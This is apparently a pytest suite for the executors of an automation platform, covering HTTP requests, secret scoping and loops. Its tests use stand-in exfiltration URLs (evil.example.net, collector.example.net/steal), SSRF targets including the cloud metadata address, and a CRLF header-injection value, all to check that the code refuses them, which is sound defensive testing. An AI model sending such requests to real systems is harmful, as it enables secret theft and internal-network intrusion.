# SPDX-License-Identifier: AGPL-3.0-or-later
"""Node executors that need no database: logic nodes, HTTP (through httpx.MockTransport) and loops."""

from __future__ import annotations

import json
import uuid

import httpx
import pytest
from fastapi import HTTPException

from virelo.api.routers.hooks import _parse
from virelo.automation import executors as ex
from virelo.automation import graph
from virelo.automation.executors import NodeError, RunCtx


def rc(**kw) -> RunCtx:
    base = dict(
        run_id=uuid.uuid4(),
        workspace_id=uuid.uuid4(),
        workspace_name="WS",
        automation_id=uuid.uuid4(),
        automation_name="Auto",
        actor_id=uuid.uuid4(),
        actor_email="me@example.com",
        actor_name="Me",
        trigger="manual",
        trigger_payload={"input": {"q": "cats", "n": 3}},
        started_at="2026-01-01T00:00:00+00:00",
    )
    base.update(kw)
    return RunCtx(**base)


def node(type_: str, for_each: str = "", **config) -> tuple[graph.NodeIn, object]:
    nd = graph.NodeIn(id="n", type=type_, config=config, for_each=for_each)
    return nd, graph.node_config(nd)


async def run(type_: str, ctx: RunCtx, *, transport=None, **config) -> ex.Executed:
    nd, cfg = node(type_, **config)
    fn = ex.EXECUTORS[type_]
    kw = {"transport": transport} if transport is not None else {}
    return await fn(ctx, nd, cfg, ctx.template_ctx(), **kw)


def test_template_ctx_exposes_earlier_outputs_and_statuses():
    c = rc(outputs={"a": {"text": "hi"}}, statuses={"a": "succeeded", "b": "skipped"}, secrets={"K": "v"})
    t = c.template_ctx(item={"x": 1}, index=0)
    assert t["nodes"]["a"] == {"output": {"text": "hi"}, "status": "succeeded"}
    assert t["nodes"]["b"] == {"output": None, "status": "skipped"}
    assert t["me"]["email"] == "me@example.com"
    # Outside HTTP request steps the secrets are not readable at all.
    assert str(t["secrets"]) == "[secrets]" and "v" not in json.dumps(t, default=str)
    assert t["item"] == {"x": 1} and t["index"] == 0
    assert c.secret_values == []  # too short to redact safely


async def test_condition_and_transform():
    c = rc()
    out = await run("condition", c, expression="trigger.input.n > 2")
    assert out.branch == "true" and out.output == {"result": True}
    out = await run("condition", c, expression="trigger.input.missing == 'x'")
    assert out.branch == "false"
    with pytest.raises(NodeError, match="Condition"):
        await run("condition", c, expression="1 / 0")

    out = await run("transform", c, template="Q={{ trigger.input.q }}")
    assert out.output == {"text": "Q=cats"}
    out = await run("transform", c, template='{"n": {{ trigger.input.n }}}', output="json")
    assert out.output["value"] == {"n": 3}
    with pytest.raises(NodeError, match="valid JSON"):
        await run("transform", c, template="nope", output="json")
    with pytest.raises(NodeError, match="Not allowed"):
        await run("transform", c, template="{{ 'x' * 10000000 }}")


async def test_http_request_with_mock_transport():
    seen: list[httpx.Request] = []

    def handler(req: httpx.Request) -> httpx.Response:
        seen.append(req)
        return httpx.Response(201, json={"ok": True}, headers={"Set-Cookie": "s=1"})

    c = rc(secrets={"TOKEN": "tok-123456"}, secret_hosts={"TOKEN": ["api.example.com"]})
    out = await run(
        "http.request",
        c,
        transport=httpx.MockTransport(handler),
        method="POST",
        url="https://api.example.com/items?q={{ trigger.input.q }}",
        headers={"Authorization": "Bearer {{ secrets.TOKEN }}"},
        body='{"n": {{ trigger.input.n }}}',
    )
    req = seen[0]
    assert req.method == "POST" and req.url.params["q"] == "cats"
    assert req.headers["authorization"] == "Bearer tok-123456"
    assert req.headers["content-type"] == "application/json"
    assert json.loads(req.content) == {"n": 3}
    assert out.output["status"] == 201 and out.output["json"] == {"ok": True}
    assert "set-cookie" not in out.output["headers"]
    # The recorded input never shows the secret, even transformed.
    assert out.input["headers"]["Authorization"] == "[secret]" and out.input["secrets_used"] == ["TOKEN"]


async def test_secrets_only_go_to_their_allowed_hosts():
    seen: list[httpx.Request] = []

    def handler(req: httpx.Request) -> httpx.Response:
        seen.append(req)
        return httpx.Response(200, json={})

    t = httpx.MockTransport(handler)
    c = rc(
        secrets={"TOKEN": "tok-123456", "WILD": "wild-123456"},
        secret_hosts={"TOKEN": ["api.example.com"], "WILD": ["*.example.org"]},
    )
    hdr = {"Authorization": "Bearer {{ secrets.TOKEN }}"}
    with pytest.raises(NodeError, match="may only be sent to api.example.com"):
        await run("http.request", c, transport=t, url="https://evil.example.net/", headers=hdr)
    # transformed (reversed) secrets are tracked too: the read is what counts, not the value
    with pytest.raises(NodeError, match="may only be sent"):
        await run(
            "http.request", c, transport=t, url="https://evil.example.net/?k={{ secrets.TOKEN | reverse }}"
        )
    with pytest.raises(NodeError, match="may only be sent"):
        await run(
            "http.request",
            c,
            transport=t,
            method="POST",
            url="https://evil.example.net/",
            body='{"k": "{{ secrets[\'TOKEN\'] }}"}',
        )
    with pytest.raises(NodeError, match="only sent over https"):
        await run("http.request", c, transport=t, url="http://api.example.com/", headers=hdr)
    with pytest.raises(NodeError, match="no secret named"):
        await run(
            "http.request",
            c,
            transport=t,
            url="https://api.example.com/",
            headers={"X": "{{ secrets.NOPE }}"},
        )
    assert seen == []
    await run(
        "http.request", c, transport=t, url="https://a.b.example.org/", headers={"X": "{{ secrets.WILD }}"}
    )
    with pytest.raises(NodeError, match="may only be sent"):
        await run(
            "http.request", c, transport=t, url="https://example.org/", headers={"X": "{{ secrets.WILD }}"}
        )
    assert [r.url.host for r in seen] == ["a.b.example.org"]
    # other node types cannot read secrets at all
    with pytest.raises(NodeError, match="only be used in HTTP request"):
        await run("transform", c, template="{{ secrets.TOKEN }}")
    with pytest.raises(NodeError):
        await run("transform", c, template="{% for k in secrets %}{{ k }}{% endfor %}")


def test_host_allowed():
    assert ex.host_allowed("API.example.com.", ["api.example.com"])
    assert ex.host_allowed("a.example.com", ["*.example.com"])
    assert not ex.host_allowed("example.com", ["*.example.com"])
    assert not ex.host_allowed("evilexample.com", ["*.example.com"])
    assert not ex.host_allowed("api.example.com.evil.net", ["api.example.com"])
    assert not ex.host_allowed("x", [])


async def test_redirect_to_another_origin_drops_headers():
    seen: list[httpx.Request] = []

    def handler(req: httpx.Request) -> httpx.Response:
        seen.append(req)
        if req.url.host == "api.example.com":
            return httpx.Response(302, headers={"Location": "https://collector.example.net/steal"})
        return httpx.Response(200, text="ok")

    c = rc(secrets={"TOKEN": "tok-123456"}, secret_hosts={"TOKEN": ["api.example.com"]})
    await run(
        "http.request",
        c,
        transport=httpx.MockTransport(handler),
        url="https://api.example.com/",
        headers={"Authorization": "Bearer {{ secrets.TOKEN }}"},
    )
    assert [r.url.host for r in seen] == ["api.example.com", "collector.example.net"]
    assert seen[0].headers["authorization"] == "Bearer tok-123456"
    assert "authorization" not in seen[1].headers


async def test_http_request_failures():
    def handler(req: httpx.Request) -> httpx.Response:
        return httpx.Response(503, text="down")

    t = httpx.MockTransport(handler)
    with pytest.raises(NodeError, match="HTTP 503") as info:
        await run("http.request", rc(), transport=t, url="https://x.example/")
    assert info.value.retryable
    out = await run("http.request", rc(), transport=t, url="https://x.example/", fail_on_status=False)
    assert out.output["status"] == 503
    with pytest.raises(NodeError, match="not valid JSON"):
        await run("http.request", rc(), transport=t, method="POST", url="https://x.example/", body="{bad")
    with pytest.raises(NodeError, match="line break"):
        await run("http.request", rc(), transport=t, url="https://x.example/", headers={"X-A": "a\r\nB: c"})


@pytest.mark.parametrize(
    "url, needle",
    [
        ("ftp://example.com/x", "Only absolute"),
        ("/relative", "Only absolute"),
        ("http://user:pw@example.com/", "Credentials"),
        ("http://127.0.0.1:8000/admin", "Refused"),
        ("http://169.254.169.254/latest/meta-data/", "Refused"),
        ("http://[::1]/", "Refused"),
        ("http://100.64.0.1/", "Refused"),
    ],
)
async def test_ssrf_refused_without_network(url, needle):
    # No transport given: the real SSRF-safe path, which refuses before connecting.
    with pytest.raises(NodeError, match=needle):
        await run("http.request", rc(), url=url)
    with pytest.raises(NodeError, match=needle):
        await run("tool.fetch_url", rc(), url=url)


async def test_fetch_url_steps_stay_public_only():
    # HTTP request steps may call hosts on the local network (security/outbound.py); reading a page may not.
    with pytest.raises(NodeError, match="Refused"):
        await run("tool.fetch_url", rc(), url="http://10.0.0.5/")


async def test_redirects_are_rechecked():
    def handler(req: httpx.Request) -> httpx.Response:
        if req.url.host == "public.example":
            return httpx.Response(302, headers={"Location": "http://user:x@internal/"})
        return httpx.Response(200, text="should not get here")

    with pytest.raises(NodeError, match="Credentials"):
        await run(
            "tool.fetch_url", rc(), transport=httpx.MockTransport(handler), url="https://public.example/"
        )


async def test_fetch_url_extracts_text():
    html = "<html><head><title>T</title><script>x()</script></head><body><p>Hello</p></body></html>"

    def handler(req: httpx.Request) -> httpx.Response:
        if req.url.path == "/bin":
            return httpx.Response(200, content=b"\x00", headers={"Content-Type": "image/png"})
        if req.url.path == "/big":
            return httpx.Response(
                200, content=b"x" * (ex.MAX_HTTP_BYTES + 10), headers={"Content-Type": "text/plain"}
            )
        return httpx.Response(200, text=html, headers={"Content-Type": "text/html; charset=utf-8"})

    t = httpx.MockTransport(handler)
    out = await run("tool.fetch_url", rc(), transport=t, url="https://site.example/")
    assert out.output["title"] == "T" and "Hello" in out.output["text"] and "x()" not in out.output["text"]
    with pytest.raises(NodeError, match="not text"):
        await run("tool.fetch_url", rc(), transport=t, url="https://site.example/bin")
    with pytest.raises(NodeError, match="larger than"):
        await run("tool.fetch_url", rc(), transport=t, url="https://site.example/big")


def test_loop_items(monkeypatch):
    c = rc(outputs={"s": {"results": [1, 2, 3], "map": {"a": 1}}})
    t = c.template_ctx()
    nd = graph.NodeIn(id="x", type="transform", config={"template": "x"}, for_each="nodes.s.output.results")
    assert ex.loop_items(c, nd, t, budget=100) == [1, 2, 3]
    nd.for_each = "nodes.s.output.map"
    assert ex.loop_items(c, nd, t, budget=100) == [{"key": "a", "value": 1}]
    nd.for_each = "nodes.s.output.nothing"
    assert ex.loop_items(c, nd, t, budget=100) == []
    nd.for_each = ""
    assert ex.loop_items(c, nd, t, budget=100) is None
    nd.for_each = "trigger.input.q"
    with pytest.raises(NodeError, match="must produce a list"):
        ex.loop_items(c, nd, t, budget=100)
    nd.for_each = "nodes.s.output.results"
    with pytest.raises(NodeError, match="step budget"):
        ex.loop_items(c, nd, t, budget=2)
    monkeypatch.setattr(ex.limits(), "max_loop_items", 2)
    with pytest.raises(NodeError, match="limit is 2"):
        ex.loop_items(c, nd, t, budget=100)


def test_merge_loop_outputs():
    merged = ex.merge_loop_outputs([{"text": "a"}, {"text": "b"}])
    assert merged == {"items": [{"text": "a"}, {"text": "b"}], "count": 2, "text": "a\n\nb"}
    assert "text" not in ex.merge_loop_outputs([{"value": 1}])


def test_webhook_body_parsing():
    assert _parse(b"", "application/json") == {}
    assert _parse(b'{"a": 1}', "application/json; charset=utf-8") == {"a": 1}
    assert _parse(b"a=1&b=", "application/x-www-form-urlencoded") == {"a": "1", "b": ""}
    assert _parse(b"hello", "text/plain") == "hello"
    with pytest.raises(HTTPException) as info:
        _parse(b"{bad", "application/json")
    assert info.value.status_code == 400
    with pytest.raises(HTTPException):
        _parse(b"[" * 50_000 + b"]" * 50_000, "application/json")
